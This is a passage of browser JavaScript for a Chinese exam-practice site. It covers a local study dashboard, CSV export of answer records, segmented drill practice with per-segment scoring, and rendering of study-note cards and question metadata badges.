      wrongBank[ck] = (wrongBank[ck] || 0) + 1;
    });
    /* 各例的「我已答」用答题记录的 id 反查归属，不必展开题库 */
    for (var _i in store.ans) {
      if (!Object.prototype.hasOwnProperty.call(store.ans, _i)) continue;
      var j2 = cases.indexOf(idCase(_i));
      if (j2 >= 0) per[j2].done++;
    }
    var tot = totalAll;
    var wrongRows = cases.map(function (ck, i) {
      return { lab: (CASES[ck] || {}).name || ck, v: wrongBank[ck] || 0, c: CH[i % CH.length] };
    }).filter(function (r) { return r.v; }).sort(function (a, b) { return b.v - a.v; });
    var res = (DATA.resources || {}).items || [], rk = {}, RES = { link: "链接", lab: "实验手册", doc: "文档", img: "图片题库" };
    res.forEach(function (r) { var k = RES[r.kind] || r.kind; rk[k] = (rk[k] || 0) + 1; });
    var days = dayKeys(30), span = 0, spanOk = 0;
    days.forEach(function (d) { span += (log[d.k] || {}).n || 0; spanOk += (log[d.k] || {}).ok || 0; });
    var st = streakDays(log);
    var kpi = function (t, val, sub) {
      return '<div class="cc-kpi"><div class="t">' + t + '</div><div class="v">' + val + '</div>' +
        (sub ? '<div class="s">' + sub + '</div>' : '') + '</div>';
    };
    host.innerHTML = '<div class="dash-head"><b>数据看板</b><span>题库构成 + 你的学习记录，全部本机计算</span>' +
        '<span class="dh-btns"><button class="btn-line dh-fold" id="dhChartBtn">展开图表</button>' +
        '<button class="btn-line dh-export" id="dashExport">导出学习记录</button></span></div>' +
      '<div class="cc-kpis">' +
        kpi("全库题量", tot, cases.length + " 例 · " + bankList().length + " 库") +
        kpi("我已答", done, pctOf(done, tot) + "% 过一遍") +
        kpi("正确率", done ? pctOf(right, done) + "%" : "—", done ? right + "/" + done : "还没开始") +
        kpi("解析覆盖", pctOf(ex, tot) + "%", ex + " 题有逐题解析") +
        kpi("错题本", store.wrong.length, store.wrong.length ? "去第四例下方清" : "干净") +
        kpi("连续打卡", st ? st + " 天" : "0 天", span ? "近 30 天 " + span + " 题" : "近 30 天没练") +
      '</div>' +
      '<div class="cc-chartgrid" id="dashCharts">' +
        chartCard("各例掌握度", "已答 / 总题", svgProg(per), "四例体量差得远，看百分比不看条长") +
        chartCard("近 30 天答题", span ? "共 " + span + " 题 · 对 " + spanOk : "本机无记录", svgDays(log, days), "换设备/清缓存会清零，这里不做云同步") +
        chartCard("错题分布", store.wrong.length + " 题待清", svgHBars(wrongRows, " 题"), wrongRows.length ? "哪一例错得多，就先回头扫那例" : "没有错题") +
        chartCard("资料构成", res.length + " 份", svgHBars(Object.keys(rk).map(function (k) { return { lab: k, v: rk[k] }; }), " 份"), "外链、实验手册、文档、图片题库") +
      '</div>' + srcBlock(res) +
      '';
    var ex2 = document.getElementById("dashExport");
    if (ex2) ex2.addEventListener("click", exportLog);
    foldInit("dashCharts", "dhChartBtn", hdNarrow() ? 2 : 4, "展开 4 张图");
    foldInit("dsList", "dsBtn", hdNarrow() ? 4 : 30, "展开全部 " + res.length + " 份");
  }

  /* 资料明细：每一份都落成文字（名称 / 类型 / 说明 / 图片类另附文字版口径），
     不再只写「图片题库 3 份」这种只有数量的记录 */
  function srcBlock(res) {
    if (!res.length) return "";
    var KIND = { link: "外链", lab: "实验手册", doc: "文档", img: "图片题库" };
    var TRACK = { cloud: "云赛道", net: "网络赛道", general: "通用" };
    var rows = res.map(function (r) {
      var kind = KIND[r.kind] || r.kind;
      var bits = [];
      if (r.desc) bits.push(esc(r.desc));
      if (r.count) bits.push("规模 " + esc(r.count));
      if (r.textNote) bits.push('<span class="dsx" style="display:inline;grid-column:auto">文字版：' + esc(r.textNote) + '</span>');
      return '<li class="fold-item"><span class="dsk">' + esc(kind) + ' · ' + esc(TRACK[r.track] || r.track || "通用") + '</span>' +
        '<span class="dst">' + esc(r.title) + '</span>' +
        (bits.length ? '<span class="dsd">' + bits.join(" · ") + '</span>' : '') + '</li>';
    }).join("");
    return '<div class="dash-src"><div class="ds-head"><b>资料明细</b><span>' + res.length +
      ' 份 · 文字登记</span><button class="btn-line ds-btn" id="dsBtn">展开全部</button></div>' +
      '<ul class="ds-list" id="dsList">' + rows + '</ul></div>';
  }

  /* 首页长块折叠的通用实现：只露前 cut 条，按钮展开/收起 */
  var FOLD = {};
  function foldInit(id, btnId, cut, label) {
    var box = document.getElementById(id), btn = document.getElementById(btnId);
    if (!box || !btn) return;
    if (FOLD[id] == null) FOLD[id] = !hdNarrow();
    var items = box.querySelectorAll(".fold-item");
    if (!items.length) items = box.children;
    if (!items.length) { btn.hidden = true; return; }
    function paint() {
      for (var i = 0; i < items.length; i++) items[i].style.display = (!FOLD[id] && i >= cut) ? "none" : "";
      var rest = Math.max(0, items.length - cut);
      btn.hidden = rest <= 0;
      btn.textContent = FOLD[id] ? "收起" : (label || "展开其余 " + rest + " 条");
      var wrap = btn.parentElement;
      if (wrap && wrap.classList.contains("rmorewrap")) wrap.hidden = btn.hidden;
    }
    btn.addEventListener("click", function () { FOLD[id] = !FOLD[id]; paint(); });
    paint();
  }

  function exportLog() {
    var log = store.log || {}, rows = ["日期,答题数,答对数,正确率"];
    Object.keys(log).sort().forEach(function (k) {
      var o = log[k] || { n: 0, ok: 0 };
      rows.push(k + "," + o.n + "," + (o.ok || 0) + "," + (o.n ? Math.round((o.ok || 0) / o.n * 100) + "%" : ""));
    });
    rows.push("");
    rows.push("题号,结果,自判");
    Object.keys(store.ans || {}).forEach(function (id) {
      var r = store.ans[id] || {};
      rows.push(id + "," + (r.ok ? "对" : "错") + "," + (r.self ? "是" : ""));
    });
    if (rows.length <= 4) { rows.push("（还没有答题记录）"); }
    var blob = new Blob(["\ufeff" + rows.join("\r\n")], { type: "text/csv;charset=utf-8" });
    var a = document.createElement("a");
    a.href = URL.createObjectURL(blob);
    a.download = "学习记录-" + new Date().toISOString().slice(0, 10) + ".csv";
    document.body.appendChild(a); a.click(); a.remove();
    setTimeout(function () { URL.revokeObjectURL(a.href); }, 4000);
  }

  /* 库/例/全部题库 的显示名，标题、分段面板、听题面板都用它 */
  function bankTitle(bank) {
    if (!bank || bank === "all") return "全部题库";
    if (bank.indexOf("case:") === 0) return ((CASES[bank.slice(5)] || {}).name || "题库");
    var b = bankList().filter(function (x) { return x.key === bank; })[0];
    return (b && b.name) || "题库";
  }

  function openDrill(bank, mode, items, title, type) {
    /* 题目按库取：这一库还没到手就先去取，取完再开；已到手则直接开，零等待 */
    withBanks(bank, (bank === "all" ? "全部题库" : "这一库的题"), function () {
      openDrillNow(bank, mode, items, title, type);
    });
  }
  function openDrillNow(bank, mode, items, title, type) {
    var st = document.getElementById("stage");
    if (!st) return;
    S.bank = bank; S.mode = mode; S.i = 0; S.ghosted = false; S.recite = false; S.qa = false; S.selfJudge = null;
    /* 不是从分段面板进的，就别让段进度条赖在顶上 */
    if (mode !== "seg" && mode !== "segwrong") S.seg = null;
    /* 每进一次练习换一次乱序种子：随机档每次进来都是新顺序 */
    S.salt = (S.salt || 1) + 1; S.optPerm = {};
    S.type = (type && TYPE[type]) ? type : "all"; markTypes(); clearNextTimer();
    S.items = items || typeScopeItems();
    switchCaseTab("drill");
    st.hidden = false;
    document.body.style.overflow = "hidden";
    renderBankBar(bank.indexOf("case:") === 0 ? bank.slice(5) : null);
    renderTypeBar();
    /* 例里的库名是 "case:A"，bankList 里查不到，得回 CASES 取，
       否则点一次「随机」标题就从「第一例 · HCIA-AI」变成「题库」 */
    var baseTtl = bankTitle(bank);
    var ttl = (title || baseTtl) +
      (S.type === "all" ? "" : " · " + TYPE[S.type] + "专练");
    document.getElementById("stageBank").textContent = ttl;
    S.histId = pushHist({ bank: bank, mode: mode, type: S.type, title: ttl, total: S.items.length });
    renderAll();
  }
  function closeDrill() {
    var hr = histRec();
    if (hr) { hr.t1 = Date.now(); }
    S.histId = null;
    S.seg = null;
    var sb = document.getElementById("segBar"); if (sb) sb.hidden = true;
    document.getElementById("stage").hidden = true;
    var bb = document.getElementById("bankBar"); if (bb) { bb.hidden = true; bb.innerHTML = ""; }
    var tb = document.getElementById("typeBar"); if (tb) { tb.hidden = true; tb.innerHTML = ""; }
    clearNextTimer();
    document.body.style.overflow = "";
    persist();
    renderPlan();
    renderHomeDash();
  }

  /* ===== 分段刷题 =====
     一库题太多，整库刷既看不出进度也不好评分：按固定题数切成小段，
     一段一段打，每段单独记「最近 12 轮成绩 + 这一段的错题」，磨到清零。
     段 key = 库|每段题数|段序号，存在 store.seg 里跟着本机走。 */
  var SEG = { bank: "", size: 20, shuf: false, items: [], chunks: [], bound: false };
  var SEG_SIZE_KEY = "ld.seg.size", SEG_SHUF_KEY = "ld.seg.shuf";

  function segStore() { if (!store.seg) store.seg = {}; return store.seg; }
  function segKey(bank, size, idx) { return bank + "|" + size + "|" + idx; }
  function segRec(key) { return segStore()[key] || null; }
  function segLast(rec) {
    var rs = (rec && rec.rounds) || [];
    return rs.length ? rs[rs.length - 1] : null;
  }
  function segCut(items, size) {
    var out = [];
    for (var i = 0; i < items.length; i += size) out.push(items.slice(i, i + size));
    return out;
  }
  function segLoadSize() {
    var n = 20;
    try { n = parseInt(localStorage.getItem(SEG_SIZE_KEY) || "20", 10) || 20; } catch (e) {}
    return Math.min(200, Math.max(1, n));
  }
  function segSaveSize(n) {
    try { localStorage.setItem(SEG_SIZE_KEY, String(n)); } catch (e) {}
  }
  function segLoadShuf() {
    try { return localStorage.getItem(SEG_SHUF_KEY) === "1"; } catch (e) { return false; }
  }
  function segSaveShuf(v) {
    try { localStorage.setItem(SEG_SHUF_KEY, v ? "1" : "0"); } catch (e) {}
  }

  function openSeg() {
    var bank = S.bank || "hcia";
    withBanks(bank, "这一库的题", function () {
      SEG.bank = bank;
      /* 整库切段：不吃题型筛选，也不吃「只看错题」这类模式，否则段号会跟着筛选漂 */
      SEG.items = buildItems(bank, "seq", true);
      SEG.size = segLoadSize();
      if (SEG.items.length && SEG.size > SEG.items.length) SEG.size = SEG.items.length;
      var meta = document.getElementById("segMeta");
      if (meta) {
        meta.textContent = bankTitle(bank) + " 共 " + SEG.items.length +
          " 题。切成小段一段一段反复刷，每段单独记成绩；错的题落进这一段自己的错题库。";
      }
      var inp = document.getElementById("segN");
      if (inp) inp.value = String(SEG.size);
      SEG.shuf = segLoadShuf();
      var sh0 = document.getElementById("segShuf");
      if (sh0) sh0.checked = SEG.shuf;
      bindSegUI();
      renderSeg();
      var ov = document.getElementById("segOv");
      if (ov) ov.hidden = false;
    });
  }

  function bindSegUI() {
    if (SEG.bound) return;
    SEG.bound = true;
    var sizes = document.getElementById("segSizes");
    if (sizes) sizes.addEventListener("click", function (ev) {
      var b = ev.target.closest ? ev.target.closest("[data-n]") : null;
      if (!b) return;
      SEG.size = parseInt(b.getAttribute("data-n"), 10) || 20;
      var inp = document.getElementById("segN"); if (inp) inp.value = String(SEG.size);
      segSaveSize(SEG.size); renderSeg();
    });
    var inp = document.getElementById("segN");
    if (inp) {
      var apply = function () {
        var n = parseInt(inp.value, 10);
        if (!n || n < 1) n = 20;
        n = Math.min(200, n);
        if (SEG.items.length) n = Math.min(n, SEG.items.length);
        SEG.size = n; inp.value = String(n);
        segSaveSize(n); renderSeg();
      };
      inp.addEventListener("change", apply);
      inp.addEventListener("keydown", function (e) { if (e.key === "Enter") { e.preventDefault(); apply(); } });
    }
    var sh = document.getElementById("segShuf");
    if (sh) sh.addEventListener("change", function () { SEG.shuf = !!sh.checked; segSaveShuf(SEG.shuf); });

    var list = document.getElementById("segList");
    if (list) list.addEventListener("click", function (ev) {
      var t = ev.target.closest ? ev.target.closest("[data-seg-go],[data-seg-wrong]") : null;
      if (!t) return;
      if (t.hasAttribute("data-seg-wrong")) startSeg(parseInt(t.getAttribute("data-seg-wrong"), 10), true);
      else startSeg(parseInt(t.getAttribute("data-seg-go"), 10), false);
    });

    var bar = document.getElementById("segBar");
    if (bar) bar.addEventListener("click", function (ev) {
      var b = ev.target.closest ? ev.target.closest("[data-sb]") : null;
      if (!b) return;
      var a = b.getAttribute("data-sb"), sg = S.seg;
      if (a === "list") { openSeg(); return; }
      if (!sg) return;
      if (a === "re") startSeg(sg.idx, !!sg.only);
      else if (a === "wrong") startSeg(sg.idx, true);
      else if (a === "next") startSeg(sg.idx + 1 < SEG.chunks.length ? sg.idx + 1 : 0, false);
    });

    var btn = document.getElementById("segBtn");
    if (btn) btn.addEventListener("click", openSeg);
  }

  function renderSeg() {
    var list = document.getElementById("segList"), sum = document.getElementById("segSum");
    if (!list) return;
    SEG.chunks = segCut(SEG.items, SEG.size);
    var doneN = 0, totalQ = SEG.items.length, aggOk = 0, aggN = 0;
    SEG.chunks.forEach(function (ch, i) {
      var r = segRec(segKey(SEG.bank, SEG.size, i));
      if (r && (r.rounds || []).length) {
        doneN++;
        var lt = segLast(r);
        if (lt && lt.n) { aggOk += lt.ok; aggN += lt.n; }
      }
    });
    if (sum) {
      sum.innerHTML = '共 <b>' + totalQ + '</b> 题 · 每段 <b>' + SEG.size + '</b> 题 · 切成 <b>' +
        SEG.chunks.length + '</b> 段 · 已刷 <b>' + doneN + '</b> / ' + SEG.chunks.length + ' 段' +
        (aggN ? ' · 已刷段正确率 <b>' + Math.round(aggOk / aggN * 100) + '%</b>（' + aggOk + '/' + aggN + '）' : '');
    }
    if (!SEG.chunks.length) {
      list.innerHTML = '<div class="seg-empty">这一库还没有题，先去别的库看看。</div>';
      return;
    }
    list.innerHTML = SEG.chunks.map(function (ch, i) {
      var key = segKey(SEG.bank, SEG.size, i);
      var rec = segRec(key), last = segLast(rec);
      var wrongN = ((rec && rec.wrong) || []).length;
      var pct = last && last.n ? Math.round(last.ok / last.n * 100) : null;
      var cls = pct === null ? "none" : (pct >= 90 ? "great" : (pct >= 70 ? "mid" : "bad"));
      var from = i * SEG.size + 1, to = Math.min(totalQ, (i + 1) * SEG.size);
      var sub = last
        ? ("对 " + last.ok + " / " + last.n + " · " + ((rec.rounds || []).length) + " 轮" + (wrongN ? " · 错题 " + wrongN : " · 已清零"))
        : (ch.length + " 题 · 还没刷");
      return '<div class="seg-row' + (wrongN ? " has-wrong" : "") + '" data-seg-go="' + i + '">' +
        '<span class="sr-i">' + (i + 1 < 10 ? "0" : "") + (i + 1) + '</span>' +
        '<span class="sr-rng mono">' + from + "–" + to + '</span>' +
        '<span class="sr-rate ' + cls + '">' + (pct === null ? "未刷" : pct + "%") + '</span>' +
        '<span class="sr-sub">' + sub + '</span>' +
        (wrongN ? '<button class="linkbtn sr-w" type="button" data-seg-wrong="' + i + '">只刷错题 ' + wrongN + '</button>' : '') +
        '<button class="btn-line sr-go" type="button" data-seg-go="' + i + '">' + (pct === null ? "开刷" : "再刷") + '</button>' +
        '</div>';
    }).join("");
  }

  /* 进段：把这一段题的旧作答清掉，整段从头再来；本段成绩记在 store.seg，不动别的库 */
  function startSeg(idx, onlyWrong) {
    var ch = SEG.chunks[idx];
    if (!ch || !ch.length) { flashNav("这一段没有题"); return; }
    var key = segKey(SEG.bank, SEG.size, idx);
    var rec = segRec(key);
    var items = ch.slice();
    if (onlyWrong) {
      var ids = (rec && rec.wrong) || [];
      items = ch.filter(function (q) { return ids.indexOf(q.id) > -1; });
      if (!items.length) { flashNav("这一段已经没有错题了"); return; }
    }
    if (SEG.shuf) items = shuffleBy(items, key + ":" + (rec && (rec.rounds || []).length) + ":" + Date.now() % 9973);

    var cleared = 0;
    items.forEach(function (q) {
      if (store.ans[q.id]) cleared++;
      delete store.ans[q.id];
      delete store.sched[q.id];
      delete S.draft[q.id];
      var wi = store.wrong.indexOf(q.id);
      if (wi > -1) store.wrong.splice(wi, 1);
      if (store.wrongAt) delete store.wrongAt[q.id];
    });
    persist();

    S.seg = {
      key: key, idx: idx, bank: SEG.bank, size: SEG.size, only: !!onlyWrong, closed: false,
      ids: items.map(function (q) { return q.id; }), done: {}, ok: 0, bad: 0
    };
    var ttl = bankTitle(SEG.bank) + " · 第 " + (idx + 1) + "/" + SEG.chunks.length + " 段" + (onlyWrong ? " · 错题" : "");
    openDrillNow(SEG.bank, onlyWrong ? "segwrong" : "seg", items, ttl, "all");
    var ov = document.getElementById("segOv"); if (ov) ov.hidden = true;
    renderSegBar();
    flashNav("第 " + (idx + 1) + " 段 " + items.length + " 题" + (cleared ? "，已清掉旧作答重来" : "") + "，开始");
  }

  /* 段内每题判完一次就记一笔；一轮答满就结算 */
  function segNote(q, ok) {
    var sg = S.seg;
    if (!sg || sg.closed) return;
    if (sg.ids.indexOf(q.id) < 0) return;
    if (sg.done[q.id] !== undefined) return;
    sg.done[q.id] = ok ? 1 : 0;
    if (ok) sg.ok++; else sg.bad++;
    renderSegBar();
    var got = 0;
    for (var k in sg.done) { if (sg.done.hasOwnProperty(k)) got++; }
    if (got < sg.ids.length) return;
    /* 一轮答完 */
    sg.closed = true;
    var t = segStore();
    var r = t[sg.key] || { rounds: [], wrong: [] };
    if (!sg.only) {
      var n = sg.ok + sg.bad;
      r.rounds = (r.rounds || []).concat([{ at: Date.now(), n: n, ok: sg.ok }]).slice(-12);
      r.wrong = sg.ids.filter(function (id) { return sg.done[id] === 0; });
    } else {
      var left = (r.wrong || []).filter(function (id) { return sg.done[id] !== 1; });
      sg.ids.forEach(function (id) { if (sg.done[id] === 0 && left.indexOf(id) < 0) left.push(id); });
      r.wrong = left;
    }
    r.at = Date.now();
    t[sg.key] = r;
    persist();
    var pct = Math.round(sg.ok / Math.max(1, sg.ok + sg.bad) * 100);
    flashNav("第 " + (sg.idx + 1) + " 段完成：对 " + sg.ok + " 错 " + sg.bad + " · 正确率 " + pct +
      "%（" + (sg.only ? "错题还剩 " + (r.wrong || []).length + " 道" : "点「重刷本段」再来一轮") + "）");
    renderSegBar();
  }

  function renderSegBar() {
    var bar = document.getElementById("segBar");
    if (!bar) return;
    var sg = S.seg;
    if (!sg) { bar.hidden = true; return; }
    bar.hidden = false;
    var nm = document.getElementById("sbName"), rg = document.getElementById("sbRange");
    if (nm) nm.textContent = "第 " + (sg.idx + 1) + " 段" + (sg.only ? " · 错题" : "");
    if (rg) rg.textContent = sg.ids.length + " 题";
    var okEl = document.getElementById("sbOk"), badEl = document.getElementById("sbBad"), rateEl = document.getElementById("sbRate");
    if (okEl) okEl.textContent = sg.ok;
    if (badEl) badEl.textContent = sg.bad;
    var n = sg.ok + sg.bad, pct = n ? Math.round(sg.ok / n * 100) : null;
    if (rateEl) {
      rateEl.textContent = pct === null ? "—" : pct + "%";
      rateEl.className = pct === null ? "" : (pct >= 90 ? "great" : (pct >= 70 ? "mid" : "bad"));
    }
    var wb = document.getElementById("sbWrongBtn");
    if (wb) {
      var rec = segRec(sg.key), wn = ((rec && rec.wrong) || []).length;
      wb.textContent = "只刷错题" + (wn ? " " + wn : "");
      wb.hidden = !wn;
    }
    bar.classList.toggle("done", !!sg.closed);
  }

  function renderAll() { renderQ(); renderSheet(); renderProgress(); syncHdNow(); }

  /* 折叠顶栏后要能一眼看到「现在是什么模式、在哪个库」，所以把这两段写进标题行 */
  function syncHdNow() {
    var now = document.getElementById("hdNow");
    if (!now) return;
    var m = document.querySelector(".modes .chip.on"), b = document.querySelector(".bankbar .bkchip.on"), t = [];
    if (m) t.push(m.textContent.replace(/\s+/g, " ").trim());
    if (b) t.push(b.textContent.replace(/精\d+/g, "").replace(/\s+/g, " ").trim());
    now.textContent = t.join(" · ");
  }

  /* 手机端顶栏折叠：默认收起成一行，滚题干时自动收，点「收起/展开」可手动切 */
  var HD = { key: "tikuHub.hd.v1", min: null };
  function hdNarrow() { return window.innerWidth <= 680; }
  function setHdMin(v, save) {
    var st = document.getElementById("stage"), btn = document.getElementById("hdFold");
    if (!st) return;
    HD.min = !!v;
    st.classList.toggle("hd-min", !!v);
    if (btn) { btn.textContent = v ? "展开" : "收起顶栏"; btn.setAttribute("aria-expanded", v ? "false" : "true"); }
    if (save) { try { localStorage.setItem(HD.key, v ? "min" : "full"); } catch (e) {} }
  }
  function initHdFold() {
    var btn = document.getElementById("hdFold");
    if (!btn) return;
    var saved = null;
    try { saved = localStorage.getItem(HD.key); } catch (e) {}
    HD.min = saved ? saved === "min" : hdNarrow();
    setHdMin(HD.min, false);
    btn.addEventListener("click", function () {
      setHdMin(!HD.min, true);
      if (!HD.min) { var q = document.querySelector(".qmain"); if (q) q.scrollTop = 0; }
    });
    var qm = document.querySelector(".qmain");
    if (qm) qm.addEventListener("scroll", function () {
      if (hdNarrow() && !HD.min && qm.scrollTop > 90) setHdMin(true, false);
    }, { passive: true });
    window.addEventListener("resize", function () {
      if (!hdNarrow()) { document.getElementById("stage").classList.remove("hd-min"); }
      else if (HD.min) document.getElementById("stage").classList.add("hd-min");
    });
  }

  /* 首页「今日任务 + 全库题表」原来恒定 display:none，等于没有入口；
     改成默认收起、一次点击展开，状态记在本机 */
  function initExtraFold() {
    var box = document.getElementById("homeExtra"), btn = document.getElementById("extraBtn");
    if (!box || !btn) return;
    var on = false;
    try { on = localStorage.getItem("tikuHub.extra.v1") === "1"; } catch (e) {}
    function paint() {
      box.classList.toggle("on", on);
      btn.textContent = on ? "收起今日任务 · 全库题表" : "展开今日任务 · 全库题表";
      btn.setAttribute("aria-expanded", on ? "true" : "false");
    }
    btn.addEventListener("click", function () {
      on = !on;
      try { localStorage.setItem("tikuHub.extra.v1", on ? "1" : "0"); } catch (e) {}
      paint();
    });
    paint();
  }

  /* ===== 学习记录（笔记） ===== */
  var NT = { track: "all", q: "", show: 0 };
  function noteMatch(n, kw) {
    if (!kw) return true;
    var hay = [n.t, n.src, n.d, (n.tags || []).join(" "), (n.pts || []).join(" "), (n.cmd || []).join(" ")].join(" ").toLowerCase();
    return kw.split(/\s+/).every(function (w) { return hay.indexOf(w) >= 0; });
  }
  function noteCard(n, track) {
    var pts = (n.pts || []).map(function (t) { return "<li>" + esc(t) + "</li>"; }).join("");
    var cmd = (n.cmd || []).length
      ? '<pre class="ncmd"><code>' + esc(n.cmd.join("\n")) + '</code><button class="ncopy" type="button">复制</button></pre>'
      : "";
    var tags = (n.tags || []).slice(0, 3).map(function (t) { return '<span class="ntag">' + esc(t) + "</span>"; }).join("");
    var rel = n.rel ? '<a class="nrel" href="#" data-rel="' + esc(n.rel) + '">去相关题库 →</a>' : "";
    var refs = (n.ref || []).map(function (r) {
      return '<a class="nref" href="' + esc(r.u) + '" target="_blank" rel="noopener noreferrer">配套资料：' + esc(r.n) + " ↗</a>";
    }).join("");
    return '<article class="ncard" data-id="' + esc(n.id) + '">' +
      '<div class="nh">' + tags + '<span class="nd">' + esc(n.d || "") + " · " + esc(track || "") + "</span></div>" +
      "<h3>" + esc(n.t) + "</h3>" +
      (pts ? '<ul class="npts">' + pts + "</ul>" : "") +
      cmd +
      (refs ? '<div class="nrefs">' + refs + "</div>" : "") +
      '<div class="nf"><span>来源：' + esc(n.src || "—") + "</span>" + rel + "</div>" +
      "</article>";
  }
  function renderNotes() {
    var grid = document.getElementById("nGrid");
    if (!grid) return;
    var NB = DATA.notes;
    if (!NB || !NB.items) { grid.innerHTML = '<div class="nempty">笔记数据没加载到。</div>'; return; }
    var chips = document.getElementById("nChips");
    if (chips && !chips.getAttribute("data-built")) {
      var order = NB.tracks.map(function (t) { return t.id; });
      var count = function (id) { return NB.items.filter(function (n) { return id === "all" || n.track === id; }).length; };
      var html = '<button class="on" data-k="all">全部 <span class="nnum">' + count("all") + "</span></button>";
      NB.tracks.forEach(function (t) {
        html += '<button data-k="' + esc(t.id) + '">' + esc(t.name) + ' <span class="nnum">' + count(t.id) + "</span></button>";
      });
      chips.innerHTML = html;
      chips.setAttribute("data-built", "1");
      chips.addEventListener("click", function (e) {
        var b = e.target.closest("button[data-k]");
        if (!b) return;
        Array.prototype.forEach.call(chips.children, function (x) { x.classList.toggle("on", x === b); });
        NT.track = b.getAttribute("data-k");
        NT.show = 0;
        renderNotes();
      });
    }
    var qEl = document.getElementById("nQ");
    if (qEl && !qEl.getAttribute("data-bound")) {
      qEl.setAttribute("data-bound", "1");
      qEl.addEventListener("input", function () { NT.q = qEl.value.trim().toLowerCase(); NT.show = 0; renderNotes(); });
    }
    var kw = NT.q;
    var list = NB.items.filter(function (n) {
      return (NT.track === "all" || n.track === NT.track) && noteMatch(n, kw);
    });
    var limit = NT.show || (hdNarrow() ? 6 : 12);
    var shown = list.slice(0, limit);
    var trackName = {};
    NB.tracks.forEach(function (t) { trackName[t.id] = t.name; });
    grid.innerHTML = shown.length
      ? shown.map(function (n) { return noteCard(n, trackName[n.track]); }).join("")
      : '<div class="nempty">这个条件下没有条目，换个词或切回「全部」。</div>';
    var cnt = document.getElementById("nCnt");
    if (cnt) cnt.textContent = list.length + " 条" + (list.length > shown.length ? " · 显示 " + shown.length : "");
    var wrap = document.getElementById("nMoreWrap"), more = document.getElementById("nMore");
    if (wrap && more) {
      wrap.hidden = list.length <= shown.length;
      more.textContent = "展开更多（还有 " + Math.max(0, list.length - shown.length) + " 条）";
      if (!more.getAttribute("data-bound")) {
        more.setAttribute("data-bound", "1");
        more.addEventListener("click", function () {
          NT.show = (NT.show || (hdNarrow() ? 6 : 12)) + (hdNarrow() ? 8 : 16);
          renderNotes();
        });
      }
    }
    grid.querySelectorAll(".ncopy").forEach(function (b) {
      b.addEventListener("click", function () {
        var code = b.parentElement.querySelector("code").innerText;
        var done = function () { b.textContent = "已复制"; b.classList.add("done"); setTimeout(function () { b.textContent = "复制"; b.classList.remove("done"); }, 1400); };
        if (navigator.clipboard && navigator.clipboard.writeText) {
          navigator.clipboard.writeText(code).then(done, function () { fallbackCopy(code); done(); });
        } else { fallbackCopy(code); done(); }
      });
    });
    function fallbackCopy(txt) {
      var ta = document.createElement("textarea");
      ta.value = txt; ta.style.position = "fixed"; ta.style.opacity = "0";
      document.body.appendChild(ta); ta.select();
      try { document.execCommand("copy"); } catch (e) {}
      document.body.removeChild(ta);
    }
    grid.querySelectorAll("[data-rel]").forEach(function (a) {
      a.addEventListener("click", function (e) {
        e.preventDefault();
        openDrill(a.getAttribute("data-rel"), "seq");
        if (hdNarrow()) setHdMin(true, false);
      });
    });
  }

  /* 选项乱序：只换显示次序，字母仍是原卷字母。
     这样「正确答案 B」、答题卡里的「你的答案」、解析里的引文全都对得上，
     不会出现「屏幕上标着 B 的那一行其实不是原卷 B」。 */
  function optOrder(q) {
    if (!q || !q.o) return [];
    var idx = q.o.map(function (_, i) { return i; });
    if (!SET.optShuffle || q.o.length < 3) return idx;
    var key = q.id + ":" + S.salt;
    if (!S.optPerm) S.optPerm = {};
    if (!S.optPerm[key]) S.optPerm[key] = shuffleBy(idx, "opt:" + key);
    return S.optPerm[key];
  }

  function renderQ() {
    var q = S.items[S.i];
    var stem = document.getElementById("stem"), opts = document.getElementById("opts"),
      meta = document.getElementById("qmeta"), fb = document.getElementById("fb");
    if (!q) {
      meta.innerHTML = "";
      stem.textContent = "这个筛选下没有题目。";
      opts.innerHTML = "";
      fb.hidden = true;
      return;
    }
    var tier = TIER[q.tier] || { t: "未分档", d: "" };
    var vs0 = verifyStatus(q);
    var jb0 = document.getElementById("judgeBox");
    if (jb0 && jb0.getAttribute("data-qid") !== String(q.id)) { jb0.hidden = true; jb0.className = "judgebox"; }
    var inCase = S.bank.indexOf("case:") === 0;
    var mFull = '<span class="pill">' + (TYPE[q.t] || "单选") + '</span>' +
      (noKey(q) ? '<span class="pill selfpill">未给答案 · 自判</span>' : '') +
      '<span class="mono">第 ' + (q.no || "—") + ' 题</span>' +
      '<span class="tier"><i class="dot ' + tier.d + '"></i>' + tier.t + '</span>' +
      '<span>' + esc(q.topic || "未归类") + '</span>' +
      (q.paper ? '<span class="pill paperpill" title="这一题所属的套卷">' + esc(q.paper) + '</span>' : '') +
      (q.sec ? '<span class="pill secpill" title="卷内题型节">' + esc(q.sec) + '</span>' : '') +
      (q.group ? '<span class="mono">' + esc(q.group) + '</span>' : '') +
      (q.score ? '<span class="pill scorepill" title="分值">' + q.score + ' 分</span>' : '') +
      (inCase && !q.setKey ? '<span class="pill srctag" title="' + esc(q.bn || bankName(q.b)) + '">来源 · ' + esc(shortBankName(q.b)) + '</span>' : '') +
      (q.setKey ? '<span class="pill settag" title="' + esc((q.setSrc || "") + " · 上传于 " + (q.setDate || "") + " · 单独成套，可独立搜、独立练") + '">套 · ' + esc(shortBankName(q.b)) + ' · ' + esc(q.setDate || "") + '</span>' : '') +
      (q.xv ? '<span class="pill xvtpill" title="同一题的另一种转录答案为「' + esc((q.xv.a || []).join("、") || "空") + '」（' + esc(q.xv.bank || "其他库") + ' 第 ' + esc(q.xv.no) + ' 题，相似度 ' + esc(q.xv.r) + '）">双版' + (q.xv.state === "缺答案" ? "互补" : "不一致") + '</span>' : '') +
      (q.ex && q.ex.w ? '<span class="pill exppill" title="本库已有逐题手写解析">精讲</span>' : '') +
      (q.dupOf ? '<span class="pill duppill" title="与第 ' + esc(q.dupOf) + ' 题题干、选项、答案完全相同，练一遍即可">重复题</span>' : '') +
      (q.inferred ? '<span class="pill infpill" title="' + esc(q.answerNote || "答案由站点推定，非平台判分") + '">推定</span>' : '') +
      (SET.read !== "full" ? '' :
      vs0.status === "docv" ? '<span class="pill vpill-doc">文档核定 · 未过平台</span>' :
        vs0.status === "corrected" ? '<span class="pill vpill-reviewed">平台判错 · 已核定</span>' :
        vs0.status === "doubt" ? '<span class="pill vpill-doubt">待核 · 平台不回显答案</span>' :
        vs0.status === "platform" ? '<span class="pill vpill-platform">平台已验证</span>' :
        vs0.status === "reviewed" ? '<span class="pill vpill-reviewed">复核一致</span>' :
        vs0.status === "consistent" ? '<span class="pill vpill-consistent">多源一致</span>' : '') +
      '<span class="mono" style="margin-left:auto">#' + q.id + '</span>';
    /* 简洁档：只留题型与题号，其余标签点「⋯」再看，别把题干挤下去 */
    if (SET.lean && !S.metaOpen) {
